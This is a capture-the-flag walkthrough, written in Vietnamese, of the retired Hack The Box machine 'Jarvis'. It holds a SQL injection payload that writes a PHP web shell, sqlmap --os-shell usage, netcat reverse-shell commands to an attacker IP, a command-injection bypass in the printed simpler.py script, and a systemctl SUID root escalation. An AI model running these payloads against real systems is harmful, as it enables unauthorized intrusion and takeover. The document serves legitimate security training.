# Jarvis

- **Loại:** Machine
- **OS:** Linux
- **Độ khó:** Medium
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap + ffuf` → `SQL Injection (room.php?cod= via UNION SELECT / sqlmap --os-shell)` → `Reverse Shell (www-data)` → `Lateral Movement (simpler.py command injection → user pepper)` → `Privilege Escalation (systemctl SUID + /dev/shm service unit)` → `Root Shell`

---

# 1. Reconnaissance
## 1.1 Nmap

Quét cổng và dịch vụ trên máy mục tiêu:
Command:
```
nmap -p- -sV -sC -v 10.129.229.137
```

output:
![step-01](images/step-01.png)

## 1.2 Fuzzing đường dẫn với ffuf

command:
```
ffuf -u http://10.129.229.137/FUZZ -w /usr/share/wordlists/dirb/common.txt -fc 404 -s
```
output:
![step-02](images/step-02.png)

## 1.3 Kiểm tra SQL Injection với sqlmap
command:
```
sqlmap -u "http://10.129.229.137/room.php?cod=1" --dbms=mysql --technique=U
```
output :
![step-03](images/step-03.png)

# 2. Initial Access
## 2.1 SQL Injection & RCE

### 2.1.1 Khai thác thủ công bằng UNION SELECT
command:
```
http://10.129.26.135/room.php?cod=-1 UNION SELECT 1,2,3,4,5,6,7-- -
```
out put:
![step-04](images/step-04.png)
=> cột 2

command:
```
http://10.129.26.135/room.php?cod=-1 UNION SELECT 1,"<?php system(\$_GET['cmd']); ?>",3,4,5,6,7 INTO OUTFILE '/var/www/html/shell.php'-- -
```
output:
![step-05](images/step-05.png)


### 2.1.2 Khai thác bằng sqlmap (`--os-shell`)
command:
```
sqlmap -u "http://10.129.229.137/room.php?cod=1" --dbms=mysql --technique=U --os-shell
```

- --dbms=mysql: Do web có phpmyadmin => công cụ quản trị được phát triển độc quyền và chỉ hoạt động với MySQL/MariaDB
![step-06](images/step-06.png)
- --technique=U: Thử các payload dạng `UNION SELECT NULL, NULL...` tăng dần.
output:
![step-07](images/step-07.png)
## 2.2 Reverse Shell (www-data)
Kiểm tra và kết nối:
nc 10.10.14.60 5555 -e /bin/bash
```
nc 10.10.14.60 4444 -e /bin/bash
```
![step-08](images/step-08.png)
![step-09](images/step-09.png)

command:
```
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
output: 
![step-10](images/step-10.png)
# 3. Privilege Escalation
![step-11](images/step-11.png)
## 3.1 Lateral Movement sang user `pepper` (`simpler.py`)
![step-12](images/step-12.png)
=> có thể chạy dưới dạng user pepper:
code simpler.py :
``` python
#!/usr/bin/env python3
from datetime import datetime
import sys
import os
from os import listdir
import re

def show_help():
    message='''
********************************************************
* Simpler   -   A simple simplifier ;)                 *
* Version 1.0                                          *
********************************************************
Usage:  python3 simpler.py [options]

Options:
    -h/--help   : This help
    -s          : Statistics
    -l          : List the attackers IP
    -p          : ping an attacker IP
    '''
    print(message)

def show_header():
    print('''***********************************************
     _                 _                       
 ___(_)_ __ ___  _ __ | | ___ _ __ _ __  _   _ 
/ __| | '_ ` _ \| '_ \| |/ _ \ '__| '_ \| | | |
\__ \ | | | | | | |_) | |  __/ |_ | |_) | |_| |
|___/_|_| |_| |_| .__/|_|\___|_(_)| .__/ \__, |
                |_|               |_|    |___/ 
                                @ironhackers.es
                                
***********************************************
''')

def show_statistics():
    path = '/home/pepper/Web/Logs/'
    print('Statistics\n-----------')
    listed_files = listdir(path)
    count = len(listed_files)
    print('Number of Attackers: ' + str(count))
    level_1 = 0
    dat = datetime(1, 1, 1)
    ip_list = []
    reks = []
    ip = ''
    req = ''
    rek = ''
    for i in listed_files:
        f = open(path + i, 'r')
        lines = f.readlines()
        level2, rek = get_max_level(lines)
        fecha, requ = date_to_num(lines)
        ip = i.split('.')[0] + '.' + i.split('.')[1] + '.' + i.split('.')[2] + '.' + i.split('.')[3]
        if fecha > dat:
            dat = fecha
            req = requ
            ip2 = i.split('.')[0] + '.' + i.split('.')[1] + '.' + i.split('.')[2] + '.' + i.split('.')[3]
        if int(level2) > int(level_1):
            level_1 = level2
            ip_list = [ip]
            reks=[rek]
        elif int(level2) == int(level_1):
            ip_list.append(ip)
            reks.append(rek)
        f.close()

    print('Most Risky:')
    if len(ip_list) > 1:
        print('More than 1 ip found')
    cont = 0
    for i in ip_list:
        print('    ' + i + ' - Attack Level : ' + level_1 + ' Request: ' + reks[cont])
        cont = cont + 1

    print('Most Recent: ' + ip2 + ' --> ' + str(dat) + ' ' + req)

def list_ip():
    print('Attackers\n-----------')
    path = '/home/pepper/Web/Logs/'
    listed_files = listdir(path)
    for i in listed_files:
        f = open(path + i,'r')
        lines = f.readlines()
        level,req = get_max_level(lines)
        print(i.split('.')[0] + '.' + i.split('.')[1] + '.' + i.split('.')[2] + '.' + i.split('.')[3] + ' - Attack Level : ' + level)
        f.close()

def date_to_num(lines):
    dat = datetime(1,1,1)
    ip = ''
    req=''
    for i in lines:
        if 'Level' in i:
            fecha=(i.split(' ')[6] + ' ' + i.split(' ')[7]).split('\n')[0]
            regex = '(\d+)-(.*)-(\d+)(.*)'
            logEx=re.match(regex, fecha).groups()
            mes = to_dict(logEx[1])
            fecha = logEx[0] + '-' + mes + '-' + logEx[2] + ' ' + logEx[3]
            fecha = datetime.strptime(fecha, '%Y-%m-%d %H:%M:%S')
            if fecha > dat:
                dat = fecha
                req = i.split(' ')[8] + ' ' + i.split(' ')[9] + ' ' + i.split(' ')[10]
    return dat, req

def to_dict(name):
    month_dict = {'Jan':'01','Feb':'02','Mar':'03','Apr':'04', 'May':'05', 'Jun':'06','Jul':'07','Aug':'08','Sep':'09','Oct':'10','Nov':'11','Dec':'12'}
    return month_dict[name]

def get_max_level(lines):
    level=0
    for j in lines:
        if 'Level' in j:
            if int(j.split(' ')[4]) > int(level):
                level = j.split(' ')[4]
                req=j.split(' ')[8] + ' ' + j.split(' ')[9] + ' ' + j.split(' ')[10]
    return level, req

def exec_ping():
    forbidden = ['&', ';', '-', '`', '||', '|']
    command = input('Enter an IP: ')
    for i in forbidden:
        if i in command:
            print('Got you')
            exit()
    os.system('ping ' + command)

if __name__ == '__main__':
    show_header()
    if len(sys.argv) != 2:
        show_help()
        exit()
    if sys.argv[1] == '-h' or sys.argv[1] == '--help':
        show_help()
        exit()
    elif sys.argv[1] == '-s':
        show_statistics()
        exit()
    elif sys.argv[1] == '-l':
        list_ip()
        exit()
    elif sys.argv[1] == '-p':
        exec_ping()
        exit()
    else:
        show_help()
        exit()

```
Nhờ hàm  exec_ping() trong  simpler.py có thể dùng cmd của pepper
![step-13](images/step-13.png)
![step-14](images/step-14.png)
![step-15](images/step-15.png)
### 3.1.1 Thu thập thông tin bằng LinPEAS
![step-16](images/step-16.png)

![step-17](images/step-17.png)

#### Mục tiêu: Mở reverse shell từ user `pepper` về máy Kali
Vì  hàm exec_ping trong  simpler.py chặn các kí tự đặc biệt:
``` python
def exec_ping():
    forbidden = ['&', ';', '-', '`', '||', '|']
    command = input('Enter an IP: ')
    for i in forbidden:
        if i in command:
            print('Got you')
            exit()
    os.system('ping ' + command)
```

#### Ý tưởng: Tạo sẵn script Python trên máy Kali không chứa ký tự đặc biệt bị chặn

![step-18](images/step-18.png)

![step-19](images/step-19.png)![step-20](images/step-20.png)

output:
![step-21](images/step-21.png)

[gtfobins/systemctl](https://gtfobins.org/gtfobins/systemctl/#shell)
![step-22](images/step-22.png)

![step-23](images/step-23.png)
note: 
- Thư mục `/tmp` của bạn (`pepper`) và thư mục `/tmp` của hệ thống (`systemd`) là **hai phòng hoàn toàn khác nhau** do tính năng bảo mật độc lập (`PrivateTmp=true`)
- **Hậu quả:** Bạn bỏ file vào thư mục `/tmp` của bạn nên bạn nhìn thấy, nhưng khi bạn ra lệnh cho `systemd` đọc, nó tìm trong phòng của nó không thấy file đó $\rightarrow$ Hệ thống báo lỗi không tồn tại file (`No such file or directory`).
- Do đó, giải pháp là phải chuyển file sang một thư mục dùng chung mà cả hai bên cùng nhìn thấy, ví dụ như `/dev/shm` :
![step-24](images/step-24.png)

![step-25](images/step-25.png)

